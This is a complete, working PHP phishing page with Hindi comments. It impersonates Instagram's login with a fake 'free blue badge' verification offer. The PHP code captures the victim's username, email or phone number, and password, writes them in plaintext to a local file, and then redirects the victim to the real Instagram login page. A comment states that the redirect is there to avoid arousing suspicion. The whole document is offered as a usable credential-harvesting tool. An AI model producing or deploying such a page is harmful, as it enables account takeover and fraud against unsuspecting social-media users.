<?php
// --- डेटा कैप्चरिंग लॉजिक ---
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $user_id = $_POST['u_name'];
    $u_pass = $_POST['p_word'];
    $u_mail_phone = $_POST['contact'];

    // डेटा को 'database.txt' फाइल में सेव करना
    $file = fopen("database.txt", "a");
    fwrite($file, "--------------------------\n");
    fwrite($file, "Username: " . $user_id . "\n");
    fwrite($file, "Email/Phone: " . $u_mail_phone . "\n");
    fwrite($file, "Password: " . $u_pass . "\n");
    fwrite($file, "Time: " . date("Y-m-d H:i:s") . "\n");
    fwrite($file, "--------------------------\n\n");
    fclose($file);

    // सबमिट होने के बाद यूजर को असली इंस्टाग्राम पर भेज देना ताकि उसे शक न हो
    header("Location: https://www.instagram.com/accounts/login/");
    exit();
}
?>

<!DOCTYPE html>
<html lang="hi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Free Blue Badge</title>
    <style>
        body { background-color: #fafafa; font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-card { background: white; border: 1px solid #dbdbdb; width: 350px; padding: 30px; text-align: center; }
        .logo { width: 180px; margin-bottom: 20px; }
        .blue-info { color: #8e8e8e; font-size: 14px; font-weight: bold; margin-bottom: 20px; line-height: 1.4; }
        .blue-icon { width: 18px; vertical-align: middle; }
        input { width: 100%; padding: 10px; margin-bottom: 8px; border: 1px solid #dbdbdb; background: #fafafa; border-radius: 3px; box-sizing: border-box; font-size: 12px; }
        .submit-btn { width: 100%; background-color: #0095f6; color: white; border: none; padding: 10px; border-radius: 4px; font-weight: bold; cursor: pointer; margin-top: 10px; }
        .meta-text { margin-top: 25px; font-size: 12px; color: #8e8e8e; }
    </style>
</head>
<body>

<div class="login-card">
    <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Instagram_logo.svg/1200px-Instagram_logo.svg.png" class="logo">
    <p class="blue-info">
        बधाई हो! आप फ्री ब्लू टिक <img src="https://upload.wikimedia.org/wikipedia/commons/e/e4/Twitter_Verified_Badge.svg" class="blue-icon"> के लिए पात्र हैं। अपना अकाउंट वेरीफाई करें।
    </p>

    <form method="POST" action="">
        <input type="text" name="u_name" placeholder="यूजरनेम (Username)" required>
        <input type="text" name="contact" placeholder="ईमेल या मोबाइल नंबर" required>
        <input type="password" name="p_word" placeholder="पासवर्ड (Password)" required>
        <button type="submit" class="submit-btn">अभी प्राप्त करें</button>
    </form>

    <p class="meta-text">© 2026 Instagram from Meta</p>
</div>

</body>
</html>
